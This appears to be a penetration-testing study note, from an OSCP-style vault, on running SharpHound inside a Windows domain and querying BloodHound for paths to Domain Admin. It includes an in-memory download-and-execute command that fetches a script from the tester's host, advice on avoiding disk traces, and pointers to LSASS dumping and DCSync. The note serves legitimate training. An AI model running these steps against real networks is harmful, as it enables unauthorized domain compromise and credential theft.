# SharpHound

## When

You have a shell on a domain-joined Windows host and need to collect the AD graph from inside the network, without running `bloodhound-python` from Kali.

## Goal

Collect users, groups, computers, sessions and ACLs, then load the ZIP in BloodHound and read the shortest path to Domain Admin.

## Collection

```powershell
Get-Help Invoke-BloodHound
```

```powershell
Invoke-BloodHound -CollectionMethod All
Invoke-BloodHound -CollectionMethod All -OutputDirectory <path> -OutputPrefix "audit"
```

> `-CollectionMethod All` includes sessions and ACLs. Without `-OutputDirectory` the ZIP lands in the current directory.

```powershell
Invoke-BloodHound -CollectionMethod All -Loop -LoopDuration 00:05:00
```

> `-Loop` keeps collecting in the background every 5 minutes: useful to catch a Domain Admin logon that happens later. The flag is `-Loop`, not `--Loop`.

### Collection methods

| Method | Collects |
| --- | --- |
| `Default` | users, groups, computers, sessions, trusts |
| `All` | everything, including ACLs and GPOs |
| `Session` | only sessions (fast, for `HasSession` paths) |
| `ACL` | only ACLs |
| `LoggedOn` | privileged users logged on to each host |

> `All` is the safe choice. `Session` is much faster when you only need to find where a Domain Admin is logged on.

### When to use it

- **Not at the start.** The first collection is `bloodhound-python -c All --zip` from Kali: same graph, no upload, no file on the target.
- **Use SharpHound when** `bloodhound-python` returned no sessions (RPC filtered), when the host sees a subnet Kali cannot reach, or when you need `-CollectionMethod LoggedOn`.
- **After a foothold, re-collect only sessions** with `-CollectionMethod Session`. Do not repeat the full collection: users, groups, computers and ACLs do not change, and it costs 10–20 minutes.
- **Mark every new host as Owned** in BloodHound. That is what makes new paths appear, not a new collection.

> Sessions are dynamic: a Domain Admin who logs on after your first collection is not in the old graph. This is the only part worth refreshing.

### Run it in memory

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<your-ip>/SharpHound.ps1')
Invoke-BloodHound -CollectionMethod All
```

> Avoids writing the script to disk. The ZIP is still written, so clean it up if the engagement requires it.

## Load in BloodHound

```text
Upload Data → select the ZIP → wait for the import
```

> Mark your user and every host where you have local admin as **Owned**. BloodHound only computes shortest paths from owned objects.

## Queries

```text
MATCH (m:Computer) RETURN m
MATCH (m:User) RETURN m
MATCH p = (c:Computer)-[:HasSession]->(m:User) RETURN p
```

> The third query shows active sessions: a Domain Admin session on a workstation is a direct path.

### Pre-built queries

- **Shortest Paths to Domain Admins from Owned Principals**
- Find Workstations where Domain Users can RDP
- Find Servers where Domain Users can RDP
- Find Computers where Domain Users are Local Admin
- Find Principals with DCSync Rights

> Start from the first one. The others answer specific questions once you have a foothold.

## Next

| Finding | Go to |
| --- | --- |
| `Kerberoastable` | [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting\|Kerberoasting]] |
| `AS-REP Roastable` | [[AS-REP Roasting\|AS-REP Roasting]] |
| `HasSession` of a privileged user | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] dump |
| `DCSync` rights | [[DCSync\|DCSync]] |
| Full playbook | [[OSCP/TTP/🗄️ Active Directory/Playbook\|Assumed Breach]] |

## Related

- [[Bloodhound|Bloodhound]]
- [[OSCP/TTP/🗄️ Active Directory/Enumeration/Index|Enumeration]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
